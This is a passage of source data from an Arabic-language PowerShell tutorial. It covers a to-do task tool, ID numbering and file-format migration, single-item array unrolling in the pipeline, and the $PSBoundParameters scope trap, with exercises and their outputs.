            { lvl: 'تحدي', t: R`الـ id بيتكرر: ضيف ٣ مهام، وامسح رقم ٣، وضيف مهمة: هتاخد ٣ تاني. صلّح [[New-Id]] بحيث الـ id عمره ما يرجع (مثلًا خزّن [[nextId]] في الملف جنب المهام).`, done: R`[[add]] و [[add]] و [[add]] و [[rm -Id 3]] و [[add]] بيدّي [[id]] ٤. وملف قديم مكتوب بالشكل الأول (قايمة بس) لسه بيتقري من غير ما يقع، وأول كتابة بتحوّله للشكل الجديد.`, sol: R`**الأول نثبت المشكلة** على الأداة زي ما هي:

~~~powershell
1..3 | ForEach-Object { .\task.ps1 add "مهمة $_" | Out-Null }
.\task.ps1 rm -Id 3 | Out-Null
(.\task.ps1 add 'مهمة جديدة').id
~~~

~~~text الناتج (PowerShell 7.7)
3
~~~

رقم ٣ رجع تاني. لو حد كان كاتب «خلّصت #3» في مكان، دلوقتي بقت بتشاور على مهمة تانية.

**التصليح:** الملف بقى object فيه [[nextId]] جنب المهام، والرقم بيزيد بس عمره ما بيقل. التغييرات على أداة الدرس:

~~~powershell
function Read-Store {
    if (-not (Test-Path $StorePath)) { return [pscustomobject]@{ nextId = 1; tasks = @() } }
    try {
        $raw = Get-Content $StorePath -Raw -Encoding utf8
        if ([string]::IsNullOrWhiteSpace($raw)) { return [pscustomobject]@{ nextId = 1; tasks = @() } }
        $data = $raw | ConvertFrom-Json
    } catch {
        throw "ملف المهام تالف: $StorePath"
    }
    if ($data -is [array] -or -not $data.PSObject.Properties['nextId']) {
        # الشكل القديم: قايمة بس
        $tasks = @($data | ForEach-Object { $_ })
        $max = ($tasks | Measure-Object -Property id -Maximum).Maximum
        return [pscustomobject]@{ nextId = [int]$max + 1; tasks = $tasks }
    }
    [pscustomobject]@{ nextId = [int]$data.nextId; tasks = @($data.tasks | ForEach-Object { $_ }) }
}

function Write-Store {
    param([int]$NextId, [array]$Tasks)
    $dir = Split-Path -Parent $StorePath
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force -WhatIf:$false -Confirm:$false | Out-Null }
    $tmp = "$StorePath.tmp"
    [pscustomobject]@{ nextId = $NextId; tasks = @($Tasks) } | ConvertTo-Json -Depth 5 | Set-Content -Path $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
    Move-Item -Path $tmp -Destination $StorePath -Force -WhatIf:$false -Confirm:$false
}
~~~

و [[New-Id]] اتشالت. في [[Add-Task]] بقت [[$store = Read-Store]] و [[id = $store.nextId]] والحفظ [[Write-Store -NextId ($store.nextId + 1) -Tasks (@($tasks) + $task)]]. وفي [[done]] و [[rm]] و [[list]] و [[stats]] بنقرا [[(Read-Store).tasks]] ونرجّع [[nextId]] زي ما هو وإحنا بنحفظ.

~~~powershell
# نفس التجربة على النسخة الجديدة
1..3 | ForEach-Object { .\task2.ps1 add "مهمة $_" -StorePath $s2 | Out-Null }
.\task2.ps1 rm -Id 3 -StorePath $s2 | Out-Null
(.\task2.ps1 add 'مهمة جديدة' -StorePath $s2).id
(Get-Content $s2 -Raw | ConvertFrom-Json).nextId

# ملف قديم مكتوب قايمة بس
'[{"id":1,"text":"a","tag":"general","due":null,"done":false,"created":"x"},{"id":2,"text":"b","tag":"general","due":null,"done":false,"created":"x"}]' | Set-Content $old -Encoding utf8
@(.\task2.ps1 list -StorePath $old).Count
(.\task2.ps1 add 'c' -StorePath $old).id
(Get-Content $old -Raw).Substring(0, 30)
~~~

~~~text الناتج (PowerShell 7.7)
4
5
2
3
{
  "nextId": 4,
  "tasks":
~~~

**الجديدة خدت ٤** والـ [[nextId]] في الملف بقى ٥. **والملف القديم** اتقري (مهمتين)، وأول [[add]] خد ٣ (أكبر id قديم + ١) واتكتب الملف بالشكل الجديد ومعاه [[nextId]] = ٤. ده اسمه migration: الأداة بتفهم الشكل القديم وبتحوّله وهي بتكتب، فاليوزر مش محتاج يعمل حاجة.

**ليه [[$data -is [array]]]؟** في 7 الملف القديم بيتقري array، وفي 5.1 بيتقري object واحد هو الـ array نفسه، والسطر [[@($data | ForEach-Object { $_ })]] بيفرده في الحالتين. وفي 5.1 كتابة الـ object الجديد مفيهاش فخ [[value]]/[[Count]] لأن الـ array هنا **خاصية** جوه object مش هي اللي داخلة الـ pipeline:

~~~text الناتج (PowerShell 5.1، نفس النسخة الجديدة)
4
5
2
3
{
    "nextId":  4,
    "tas
~~~` },
          ],
          sol: R`~~~powershell
function Get-One { return @('a') }
$r = Get-One
$r.GetType().Name
$r.Count
~~~

~~~text الناتج (PowerShell 7.7 و 5.1، اتشغّل فعلًا)
String
1
~~~

**طلع [[String]] مش [[Object[]]]**، برغم إن الدالة كاتبة [[return @('a')]] صراحة.

**ليه؟** لأن PowerShell بيكتب ناتج الدالة في الـ pipeline، والـ pipeline **بيفرد القوايم**. فالعنصر الواحد بيطلع لوحده.

و [[.Count]] طلعت ١ لأن PowerShell بيدّي [[.Count]] لأي حاجة حتى لو مش قايمة — وده بيخفي المشكلة لحد ما تحاول تعمل [[+]]. (استثناء في 5.1: الـ [[pscustomobject]] الواحد [[.Count]] بتاعه فاضي، وده بيعمل باگ تاني محلول في مثال مشروع «أداة بيانات لحاجة في حياتك».)

**وبقايمة فيها اتنين:**

~~~powershell
function Get-Two { return @('a', 'b') }
(Get-Two).GetType().Name
~~~

~~~text الناتج (7.7 و 5.1، اتشغّل فعلًا)
Object[]
~~~

**الحل في مكان الاستخدام:**

~~~powershell
$r = @(Get-One)
$r.GetType().Name
~~~

~~~text الناتج (7.7 و 5.1، اتشغّل فعلًا)
Object[]
~~~`,
          deep: {
            why: R`الفخ ده بيضرب في كل سكربت بيجمّع نتايج. بيشتغل تمام وانت بتجرّب بعنصرين، وبيقع أول ما حد يستخدمه وعنده عنصر واحد. وده بيحصل غالبًا في أول تشغيل عند اليوزر.`,
            how: R`**القاعدة:** الـ pipeline في PowerShell بيفرد القوايم (enumeration). وناتج الدالة بيعدّي في الـ pipeline. يعني:

| ترجّع | بيوصل |
|---|---|
| [[@()]] (فاضية) | [[$null]]، لأن الـ pipeline مكانش فيه ولا عنصر |
| [[@('a')]] | [['a']] نص لوحده، مش قايمة |
| [[@('a','b')]] | [[Object[]]] قايمة بجد، لأن فيه أكتر من عنصر |

**تلات حلول:**

1. **[[@( )]] عند الاستخدام** (اللي استخدمناه):
~~~powershell
$tasks = Read-Store
Write-Store -Tasks (@($tasks) + $task)
~~~

2. **[[,]] عند الإرجاع:**
~~~powershell
return , @($raw | ConvertFrom-Json)
~~~
بتمنع الفرد، بس بتلخبط اللي بيقرا الكود.

3. **اكتب النوع على المتغير:**
~~~powershell
[object[]]$tasks = Read-Store
~~~

**الأول هو الأوضح:** أي حتة بتعتمد على إن ده قايمة، لفّها [[@( )]].

**[[[pscustomobject]@{ }]] مقابل [[@{ }]]:**

| | hashtable [[@{ }]] | [[[pscustomobject]@{ }]] |
|---|---|---|
| الترتيب | مش مضمون | زي ما كتبته |
| العرض | Name/Value | جدول بأعمدة |
| الـ pipeline | عنصر واحد | عنصر واحد بخصائص |
| [[Export-Csv]] | في 5.1 بيطلع أعمدة زي [[Keys]] و [[Count]] بدل بياناتك (7 بتصلّحها) | أعمدة صح |
| [[Measure-Object -Property id]] | في 5.1 بيرمي [[The property "id" cannot be found]] (7 بتقبلها) | شغالة |

للأدوات اللي بترجّع بيانات، **دايمًا** [[[pscustomobject]]].

**[[New-Id]]:**

~~~powershell
([int]($Tasks | Measure-Object -Property id -Maximum).Maximum) + 1
~~~

أكبر id موجود + ١. مش [[$Tasks.Count + 1]]، لأن بعد ما تمسح مهمة، العدّ بيرجع لورا والـ id يتكرر.

و [[[int]]] عشان [[Measure-Object]] بيرجّع [[double]] أحيانًا.

**[[if ($Tag) { $Tag } else { 'general' }]]:** في PowerShell النص الفاضي قيمته [[False]]، فـ [[if ($Tag)]] معناها «لو اليوزر كتب تاج».`,
            when: "أي مرة بتجمّع نتايج من دالة أو أمر وتزوّد عليها.",
            mistakes: R`تجرّب بعنصرين وتفتكر الكود سليم. جرّب بصفر وبواحد كمان.

وتستخدم [[$list.Count + 1]] كـ id، فالأرقام تتكرر بعد الحذف.

وتستخدم hashtable عادية بدل [[[pscustomobject]]]، فالأعمدة تطلع بترتيب عشوائي.`
          },
          teach: R`## الفكرة

نضيف مهمة. والكود الأول وقع، والخطأ اللي طلع بيستاهل درس لوحده.

كل الناتج من تشغيل حقيقي على ويندوز 11 / PowerShell 7.7.

---

## ١. الخطأ اللي حصل بجد

الكود الأول كان كده:

~~~powershell
Write-Store -Tasks ($tasks + $task)
~~~

وأول مهمة اشتغلت تمام. والتانية (من سكربت تجربة اسمه [[try-add.ps1]]، سطره الرابع هو [[add]] التانية):

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
task.ps1: C:\Users\student\scripts\try-add.ps1:4
Line |
   4 |  .\task.ps1 add "اشتري لبن" -Tag home
     |  ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
     | Method invocation failed because [System.Management.Automation.PSObject] does not contain a method named
     | 'op_Addition'.
~~~

لاحظ إن PowerShell بيشاور على السطر اللي **نادى** الأداة، مش السطر اللي جوه [[task.ps1]]، لأن الأداة سكربت لوحده؛ والسبب الحقيقي جوه.

### نقرا الرسالة

| الحتة | معناها |
|---|---|
| [[Method invocation failed]] | محاولة نداء ميثود فشلت |
| [[[System.Management.Automation.PSObject]]] | النوع اللي حاولنا عليه: **object واحد** |
| [[does not contain a method named 'op_Addition']] | مفيش عملية [[+]] معرّفة للنوع ده |

[[op_Addition]] هو الاسم الداخلي لعملية [[+]]. يعني الرسالة بتقول: **«مش عارف أجمع على object»**.

**طب احنا كنا فاكرينه قايمة!**

---

## ٢. ليه القايمة بقت object؟

[[Read-Store]] آخر سطر فيها:

~~~powershell
return @($raw | ConvertFrom-Json)
~~~

كاتبين [[@( )]] صراحة. ومع ذلك لما كان فيه مهمة واحدة، الراجع كان object.

### نثبتها بتجربة صغيرة

~~~powershell
function Get-One { return @('a') }
$r = Get-One
$r.GetType().Name
~~~

~~~text الناتج (اتشغّل فعلًا)
String
~~~

**[[String]] مش [[Object[]]].**

~~~powershell
function Get-Two { return @('a', 'b') }
(Get-Two).GetType().Name
~~~

~~~text الناتج (اتشغّل فعلًا)
Object[]
~~~

باتنين بقت قايمة.

### السبب

ناتج أي دالة في PowerShell بيعدّي في الـ **pipeline**. والـ pipeline **بيفرد القوايم** (بيبعت العناصر واحد واحد).

~~~text
داخل الدالة          في الـ pipeline        اللي بيوصل
──────────           ───────────────        ───────────
@()                   (مفيش عناصر)          $null
@('a')                'a'                   'a'  ← نص، مش قايمة
@('a','b')            'a' ثم 'b'            Object[]
~~~

فالـ [[@( )]] اللي كتبتها جوه الدالة **اتفكّت** وهي خارجة.

### والحاجة اللي بتخفي المشكلة

~~~powershell
$r = Get-One
$r.Count
~~~

~~~text الناتج (اتشغّل فعلًا)
1
~~~

[[.Count]] بتشتغل! لأن PowerShell بيدّي [[.Count]] لأي حاجة (جرّبناها في 7 و 5.1، الاتنين ١). فانت بتفتكر إنها قايمة لحد ما تحاول [[+]].

> في 5.1 فيه استثناء واحد: [[([pscustomobject]@{ id = 1 }).Count]] بترجّع **فاضي** مش ١ (في 7 بترجّع ١). يعني object واحد راجع من [[ConvertFrom-Json]] ممكن يخلي [[if ($list.Count)]] تبقى [[False]] في 5.1 بس.

---

## ٣. الحل

~~~powershell
Write-Store -Tasks (@($tasks) + $task)
~~~

[[@( )]] **عند الاستخدام**، مش عند الإرجاع بس.

~~~powershell
$r = @(Get-One)
$r.GetType().Name
~~~

~~~text الناتج (اتشغّل فعلًا)
Object[]
~~~

### تلات حلول ممكنة

| الحل | الشكل | الرأي |
|---|---|---|
| [[@( )]] عند الاستخدام | [[@($tasks) + $task]] | **الأوضح** |
| [[,]] عند الإرجاع | [[return , @(...)]] | شغال بس بيلخبط القارئ |
| نوع صريح على المتغير | اكتب [[[array]]] قبل اسم المتغير | كويس كمان |

**القاعدة:** أي حتة في الكود بتعتمد على إن ده قايمة، لفّها [[@( )]] هناك.

---

## ٤. [[New-Id]]: رقم مش بيتكرر

~~~powershell
function New-Id {
    param([array]$Tasks)
    if ($Tasks.Count -eq 0) { return 1 }
    return ([int]($Tasks | Measure-Object -Property id -Maximum).Maximum) + 1
}
~~~

| الحتة | معناها |
|---|---|
| [[Measure-Object -Property id]] | اشتغل على عمود [[id]] |
| [[-Maximum]] | هات أكبر قيمة |
| [[.Maximum]] | الخاصية اللي فيها الناتج |
| [[[int]]] | حوّل لرقم صحيح (بيرجّع [[double]] أحيانًا) |
| [[+ 1]] | الجديد بعد الأكبر |

### ليه مش [[$Tasks.Count + 1]]؟

~~~text
المهام: 1, 2, 3
تمسح رقم 3        →  المهام: 1, 2   →  Count = 2
تضيف مهمة جديدة   →  Count + 1 = 3  →  تمام
تمسح رقم 2        →  المهام: 1, 3   →  Count = 2
تضيف مهمة جديدة   →  Count + 1 = 3  →  ✘ الرقم 3 موجود!
~~~

أكبر + ١ مبيعملش كده.

---

## ٥. [[[pscustomobject]]]: ليه مش hashtable عادية

~~~powershell
$task = [pscustomobject]@{
    id      = New-Id -Tasks $tasks
    text    = $Text
    tag     = if ($Tag) { $Tag } else { 'general' }
    due     = if ($DueSet) { $Due.ToString('yyyy-MM-dd') } else { $null }
    done    = $false
    created = (Get-Date).ToString('o')
}
~~~

| | [[@{ }]] hashtable | [[[pscustomobject]@{ }]] |
|---|---|---|
| ترتيب الخصائص | مش مضمون | زي ما كتبته |
| العرض | عمودين Name/Value | جدول بأعمدة |
| [[Export-Csv]] | في 5.1 بيطلع أعمدة زي [[Keys]] و [[Count]] بدل بياناتك | أعمدة صح |
| [[Measure-Object]] و [[Select-Object]] و [[Group-Object]] بالاسم | في 5.1 مبتلاقيش الخاصية (7 بتقبلها) | شغالة |
| [[Where-Object tag -eq]] | شغالة | شغالة |

جرّبناها في 5.1 و 7: [[Where-Object tag -eq 'work']] لقت العنصر الصح في الاتنين حتى مع hashtable. الفرق الحقيقي في الترتيب والعرض، وفي الـ cmdlets اللي في 5.1 بتدوّر على **خاصية** مش **مفتاح**، زي [[Measure-Object -Property id]] اللي [[New-Id]] بيعتمد عليه.

للأدوات اللي بترجّع بيانات: **دايمًا [[[pscustomobject]]]**.

### [[if ($Tag) { $Tag } else { 'general' }]]

في PowerShell، النص الفاضي قيمته [[False]] في الشرط. فالسطر معناه «لو اليوزر كتب تاج استخدمه، وإلا [[general]]».

---

## ٦. نشغّلها

~~~powershell
.\task.ps1 add "اكتب التقرير" -Tag work -Due 2026-11-05
~~~

~~~text الناتج (اتشغّل فعلًا)
id      : 1
text    : اكتب التقرير
tag     : work
due     : 2026-11-05
done    : False
created : 2026-12-23T21:11:22.6901085+02:00
~~~

والتانية والتالتة:

~~~powershell
.\task.ps1 add "اشتري لبن" -Tag home
.\task.ps1 add "راجع الـ PR" -Tag work
~~~

اشتغلوا من غير أي خطأ بعد إصلاح [[@( )]].

### وفي الآخر السطر ده

~~~powershell
$task
~~~

الدالة **بترجّع المهمة اللي اتعملت**. مش [[Write-Host]]، الـ object نفسه. وده اللي بيخلي ده شغال:

~~~powershell
$t = .\task.ps1 add "حاجة"
$t.id
~~~

ودي فكرة الخطوة اللي بعد الجاية.

---

## الخلاصة

- **الدالة بتفرد القايمة اللي فيها عنصر واحد.** [[return @('a')]] بترجّع نص.
- [[.Count]] بتشتغل على أي حاجة تقريبًا (إلا الـ [[pscustomobject]] الواحد في 5.1)، فهي بتخفي المشكلة.
- الحل: [[@( )]] **عند الاستخدام**، زي [[@($tasks) + $task]].
- جرّب كودك بصفر عناصر وبعنصر واحد، مش باتنين بس.
- الـ id = أكبر موجود + ١، مش [[Count + 1]] اللي بيتكرر بعد الحذف.
- [[[pscustomobject]]] مش hashtable: الترتيب بيتحفظ، والعرض بيبقى جدول، و [[Measure-Object]] و [[Export-Csv]] بيشتغلوا صح حتى في 5.1.
- الدالة بترجّع الـ object، مش بتطبعه.`,
          lines: [
            R`دالة صغيرة بتطلّع رقم المهمة الجديدة. معزولة لوحدها عشان قاعدة الترقيم تبقى في مكان واحد وسهل تختبرها.`,
            R`بتاخد المهام الموجودة. نوع [[array]] هنا بيحمي الدالة دي من فخ العنصر الواحد: لو جالها object واحد بيتحوّل لقايمة فيها عنصر، فـ [[.Count]] و [[Measure-Object]] يشتغلوا صح.`,
            R`مفيش مهام (أول مرة، أو اتمسحوا كلهم): أول رقم [[1]]. لما [[$Tasks]] تبقى [[$null]] [[.Count]] بترجّع صفر برضه، فالشرط شغال في الحالتين.`,
            R`[[Measure-Object -Property id -Maximum]] بيدوّر على أكبر قيمة في خاصية [[id]] ويحطها في [[.Maximum]]، وبيرجّعها [[Double]]، فالـ cast لـ int بيخلي الـ id رقم صحيح. أكبر + ١ مش [[Count + 1]]، لأن بعد ما تمسح مهمة من النص العدد بيقل والرقم الجديد هيتكرر.`,
            R`قفلة [[New-Id]].`,
            R`دالة أمر [[add]]. بتستخدم [[$Text]] و [[$Tag]] و [[$Due]] من parameters السكربت نفسه، لأن الدالة بتقرا متغيرات الـ scope اللي ناداها.`,
            R`[[IsNullOrWhiteSpace]] بترجّع [[True]] لو النص فاضي أو مسافات بس أو [[$null]]. مهمة من غير نص ملهاش لازمة، فبنوقف بـ [[throw]] برسالة فيها شكل الاستخدام الصح بدل ما نحفظ صف فاضي.`,
            R`بنقرا المهام الموجودة. خلي بالك من اللي بيوصل: [[$null]] لو مفيش، و object واحد مش قايمة لو فيه مهمة واحدة، وقايمة بس لو اتنين أو أكتر. ده الفخ اللي سطر [[Write-Store]] تحت بيصلّحه.`,
            R`بنعمل object جديد من hashtable. الـ cast لـ pscustomobject بيحفظ ترتيب الخصائص زي ما كتبناها، فالعرض بيطلع بأعمدة مرتبة و [[ConvertTo-Json]] و [[Export-Csv]] بيطلّعوا نفس الترتيب كل مرة.`,
            R`رقم المهمة من [[New-Id]]. بنبعت [[$tasks]] زي ما هي، والـ [[array]] اللي في [[param]] بتاعها بتتعامل مع [[$null]] والعنصر الواحد.`,
            R`نص المهمة زي ما اليوزر كتبه في [[.\task.ps1 add "..."]]، واتأكدنا فوق إنه مش فاضي.`,
            R`لو اليوزر كتب [[-Tag]] بنستخدمه، وإلا [[general]]. النص الفاضي و [[$null]] قيمتهم [[False]] جوه [[if]]، فـ [[if ($Tag)]] معناها «لو فيه تاج فعلًا». وقيمة ثابتة زي [[general]] بتخلي كل مهمة ليها تاج، فالفلترة بالتاج بعدين متتلخبطش.`,
            R`[[$DueSet]] بيقول هل اليوزر بعت [[-Due]] أصلًا (الخطوة الجاية بتشرح ليه محتاجينه). لو آه التاريخ بيتخزّن نص [[yyyy-MM-dd]] من غير ساعة، ولو لأ [[$null]] اللي بيتكتب [[null]] في الـ JSON.`,
            R`مهمة جديدة لسه مخلصتش. بنكتب الخاصية من دلوقتي حتى لو [[$false]]، عشان كل المهام يبقى ليها نفس الأعمدة و [[done]] بعدين تعدّل القيمة بس.`,
            R`وقت الإنشاء بصيغة [[o]] (ISO 8601 ومعاه فرق التوقيت) زي [[2026-12-23T21:11:22.69+02:00]]. صيغة ثابتة مش بتتغير بلغة الجهاز، فبترجع تاريخ صح لما تتقري على أي جهاز.`,
            R`قفلة الـ hashtable، والـ cast حوّلها لـ object خلاص.`,
            R`بوابة [[-WhatIf]] قبل أي كتابة. الهدف اللي بيظهر في الرسالة زي [[#3 اشتري لبن]]، و [[$( )]] لازمة عشان [[$task.id]] تتقري جوه النص. مع [[-WhatIf]] بترجّع [[False]] فنخرج والملف مبيتلمسش.`,
            R`[[@($tasks)]] بتضمن إن اللي على شمال [[+]] قايمة مهما رجع من [[Read-Store]]: [[$null]] بيبقى قايمة فاضية، والـ object الواحد قايمة فيها عنصر. من غيرها، أول ما يبقى فيه مهمة واحدة [[$tasks + $task]] بيرمي [[op_Addition]] لأن الـ object الواحد ملوش [[+]].`,
            R`متغير لوحده في سطر بيكتب قيمته في الـ output، فالدالة بترجّع المهمة كـ object. كده [[$t = .\task.ps1 add "..."]] بيدّيك [[$t.id]]، وده أحسن من [[Write-Host]] اللي بيطبع على الشاشة ومحدش يقدر يستخدمه.`,
            R`قفلة [[Add-Task]].`
          ]
        },

        {
          cmd: "مشروع ٢ — فخ النطاق",
          pre: ["ps/مشروع ٢ — add وفخ المصفوفة", "ps/function", "ps/param()"],
          ref: [
            { t: "Microsoft Learn: about_Scopes", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_scopes" },
            { t: "Microsoft Learn: about_Automatic_Variables", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_automatic_variables" },
            { t: "Microsoft Learn: about_Functions_Advanced_Methods", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_functions_advanced_methods" },
          ],
          title: "بعتّ -Due والقيمة ضاعت: $PSBoundParameters جوه الدالة",
          learn: R`تكتشف إن [[$PSBoundParameters]] جوه دالة هو بتاع الدالة، مش بتاع السكربت.`,
          out: R`الـ parameter الاختياري مبقاش بيضيع في صمت.`,
          use: {
            prog: R`ده فخ النطاق (scope): اسم واحد بيشاور على حاجتين مختلفتين حسب مكانه. نفس مشكلة [[this]] في JavaScript.`,
            cs: R`الفشل الصامت أسوأ من الـ crash: الـ crash بيقولك فين، والصمت بيخليك تدوّر أيام.`,
          },
          desc: R`تاني فخ وقعنا فيه، وده أخبث من الأول لأنه **مبيرميش error**: بتكتب [[-Due 2026-11-05]] والمهمة بتتحفظ من غير تاريخ، وخلاص.

الكود كان:

[[due = if ($PSBoundParameters.ContainsKey('Due')) { $Due.ToString('yyyy-MM-dd') } else { $null }]]

ويبان منطقي: «لو اليوزر بعت [[-Due]]، استخدمه». بس ده كان **جوه دالة** [[Add-Task]].

و [[$PSBoundParameters]] متغير **لكل دالة لوحدها**: جوه [[Add-Task]] هو بتاع [[Add-Task]] نفسها، واللي مليهاش parameters أصلًا، فهو فاضي دايمًا والشرط دايمًا [[False]].

الحل: احسبها في **مستوى السكربت** (قبل الدوال) وخزّنها في متغير:

[[$DueSet = $PSBoundParameters.ContainsKey('Due')]]

وده بيفتح موضوع أكبر: **المتغيرات في PowerShell**. الدالة **بتشوف** متغيرات اللي ناداها (عشان كده [[$Text]] و [[$Tag]] شغالين جواها من غير ما نمرّرهم)، بس **لما تكتب فيها** بتعمل نسخة محلية جديدة والأصل مبيتغيرش. ولو عايز تغيّر الأصل: [[$script:الاسم]].

و [[$PSBoundParameters]] مش بيشوف القيم الافتراضية: هو بيحتوي اللي **اليوزر كتبه** بس. وده بالظبط اللي كنا عايزينه.`,
          example: R`param([string]$Name, [int]$Age)

function Show-Inner {
    "داخل الدالة: " + ($PSBoundParameters.Keys -join ',') + " (عدد=" + $PSBoundParameters.Count + ")"
}

"مستوى السكربت: " + ($PSBoundParameters.Keys -join ',') + " (عدد=" + $PSBoundParameters.Count + ")"
Show-Inner`,
          flag: "script",
          try: R`احفظ المثال باسم [[scope-demo.ps1]] وشغّله بـ [[.\scope-demo.ps1 -Name Ali -Age 30]]. السطرين هيطلعوا إيه؟ وبعدين ضيف [[param($x)]] جوه الدالة وناديها بـ [[Show-Inner -x 1]] وشوف الفرق.`,
          practice: [
            { lvl: 'سريع', t: R`[[.\scope-demo.ps1 -Name Ali]] من غير [[-Age]].`, done: R`السطر الأول [[مستوى السكربت: Name (عدد=1)]] والتاني [[داخل الدالة:  (عدد=0)]]: الدالة لسه مش شايفة حاجة.`, sol: R`~~~powershell
.\scope-demo.ps1 -Name Ali
.\scope-demo.ps1 -Name Ali -Age 30
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج)
مستوى السكربت: Name (عدد=1)
داخل الدالة:  (عدد=0)
مستوى السكربت: Name,Age (عدد=2)
داخل الدالة:  (عدد=0)
~~~

**مستوى السكربت** شاف اللي اتكتب فعلًا: [[Name]] بس في الأولى، و [[Name,Age]] في التانية. [[-Age]] اللي متبعتتش مش موجودة خالص في القاموس، رغم إن [[$Age]] ليها قيمة (صفر).

**جوه الدالة** صفر في الحالتين: [[Show-Inner]] ملهاش [[param()]]، و [[$PSBoundParameters]] جواها هو قاموس **الدالة نفسها** مش السكربت، فهو فاضي دايمًا. ولاحظ المسافتين بعد [[الدالة:]]: [[-join]] على قايمة فاضية بيرجّع نص فاضي.` },
            { lvl: 'تطبيق', t: R`ابعت الـ parameters للدالة صراحة: [[param($Bound)]] جوه [[Show-Inner]]، وناديها [[Show-Inner -Bound $PSBoundParameters]]، واطبع [[$Bound.Keys]].`, done: R`[[.\scope-demo.ps1 -Name Ali -Age 30]] بيطبع [[Name,Age]] من جوه الدالة زي مستوى السكربت، ومن غير [[-Age]] بيطبع [[Name]] بس.`, sol: R`~~~powershell
param([string]$Name, [int]$Age)

function Show-Inner {
    param($Bound)
    "داخل الدالة: " + ($Bound.Keys -join ',') + " (عدد=" + $Bound.Count + ")"
}

"مستوى السكربت: " + ($PSBoundParameters.Keys -join ',') + " (عدد=" + $PSBoundParameters.Count + ")"
Show-Inner -Bound $PSBoundParameters
~~~

~~~text الناتج (PowerShell 7.7 و 5.1، أول مرة بـ -Age 30 وتاني مرة من غيرها)
مستوى السكربت: Name,Age (عدد=2)
داخل الدالة: Name,Age (عدد=2)
مستوى السكربت: Name (عدد=1)
داخل الدالة: Name (عدد=1)
~~~

**ليه اشتغل؟** [[$PSBoundParameters]] اتقرا في **مستوى السكربت**، فهو قاموس السكربت. وبعتناه كقيمة لـ parameter اسمه [[-Bound]]، فالدالة بقت ماسكة نفس القاموس في [[$Bound]] (نفس الـ object مش نسخة). كده الدالة بتشوف اللي اليوزر كتبه للسكربت بالظبط.

ده الحل التاني اللي في الدرس («مرّر للدالة صراحة»)، وميزته إن الدالة بقت بتاخد كل اللي محتاجاه من الـ parameters بتاعتها، فتقدر تختبرها لوحدها وتبعتلها قاموس انت عامله.` },
            { lvl: 'تحدي', t: R`[[int]] اللي متبعتش قيمته ٠ مش [[$null]]: اكتب دالة بـ [[param([int]$Age)]] بتفرّق بين «مبعتش [[-Age]]» و «بعت [[-Age 0]]» و «بعت [[-Age 5]]».`, done: R`التلات نداءات بيطبعوا ٣ رسايل مختلفة، و [[$PSBoundParameters.ContainsKey('Age')]] بيفرّق بين أول اتنين (False و True) رغم إن [[$Age]] بـ ٠ في الاتنين. و [[if ($Age)]] لوحده كان هيعتبرهم زي بعض.`, sol: R`~~~powershell
function Test-Age {
    param([int]$Age)
    if (-not $PSBoundParameters.ContainsKey('Age')) { 'مبعتش -Age خالص' }
    elseif ($Age -eq 0) { 'بعت -Age 0 صريح' }
    else { "بعت -Age $Age" }
    "    (Age = $Age، ContainsKey = $($PSBoundParameters.ContainsKey('Age'))، if ($__bt$Age) = $([bool]$Age))"
}
Test-Age
Test-Age -Age 0
Test-Age -Age 5
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج)
مبعتش -Age خالص
    (Age = 0، ContainsKey = False، if ($Age) = False)
بعت -Age 0 صريح
    (Age = 0، ContainsKey = True، if ($Age) = False)
بعت -Age 5
    (Age = 5، ContainsKey = True، if ($Age) = True)
~~~

**أول نداءين [[$Age]] فيهم صفر**، لأن [[[int]]] اللي متبعتلوش قيمة بياخد صفر مش [[$null]]. فمن القيمة لوحدها مينفعش تعرف.

**[[ContainsKey('Age')]] هو اللي فرّق:** [[False]] لما محدش كتب [[-Age]]، و [[True]] لما اتكتبت حتى لو بصفر. وعشان الدالة هنا ليها [[param()]] بتاعها، [[$PSBoundParameters]] جواها شايف [[-Age]] صح (ده مش فخ الدرس؛ الفخ كان دالة **من غير** parameters بتقرا قاموسها الفاضي).

**و [[if ($Age)]]** طلّعت [[False]] في الأولى والتانية: صفر قيمته [[False]] في الشرط، فلو اعتمدت عليها كنت هتقول «مبعتش» لواحد كتب [[-Age 0]] صريح. نفس اللي حصل مع [[-Due]] في الأداة.` },
          ],
          sol: R`~~~text الناتج (PowerShell 7.7 و 5.1، اتشغّل فعلًا)
PS> .\scope-demo.ps1 -Name Ali -Age 30
مستوى السكربت: Name,Age (عدد=2)
داخل الدالة:  (عدد=0)
~~~

**مستوى السكربت شايف الاتنين، والدالة شايفة صفر.**

[[$PSBoundParameters]] مش متغير عام؛ كل نطاق (سكربت أو دالة) عنده نسخته الخاصة اللي فيها **الـ parameters بتاعته هو**. ودالة ملهاش parameters = قاموس فاضي.

ولو ضفت [[param($x)]] للدالة وناديتها بـ [[Show-Inner -x 1]]:

~~~text الناتج (PowerShell 7.7 و 5.1، اتشغّل فعلًا)
مستوى السكربت: Name,Age (عدد=2)
داخل الدالة: x (عدد=1)
~~~

شافت بتاعتها هي بس، مش بتاعة السكربت.

**والنتيجة في أداتنا:** الشرط كان [[False]] دايمًا، والتاريخ مكانش بيتحفظ أبدًا، **من غير أي رسالة خطأ**.`,
          deep: {
            why: R`الأخطاء اللي بترمي رسالة بتتصلح بسرعة. الأخطاء اللي بتشتغل وتدّي نتيجة غلط في صمت هي اللي بتاكل ساعات. والفخ ده من النوع التاني.`,
            how: R`**قواعد النطاق (scope) في PowerShell:**

| العملية | النتيجة |
|---|---|
| الدالة **تقرا** متغير من اللي ناداها | شغّالة |
| الدالة **تكتب** في متغير من بره | بتعمل **نسخة محلية**، والأصل زي ما هو |
| [[$script:x = 5]] | بتغيّر متغير السكربت |
| [[$global:x = 5]] | بتغيّر متغير الجلسة كلها |

~~~powershell
$n = 1
function Bump { $n = $n + 1; "جوه: $n" }
Bump
"بره: $n"
~~~

بيطبع [[جوه: 2]] و [[بره: 1]].

**المتغيرات اللي بتبان مختلفة في كل نطاق:**

| المتغير | في الدالة معناه |
|---|---|
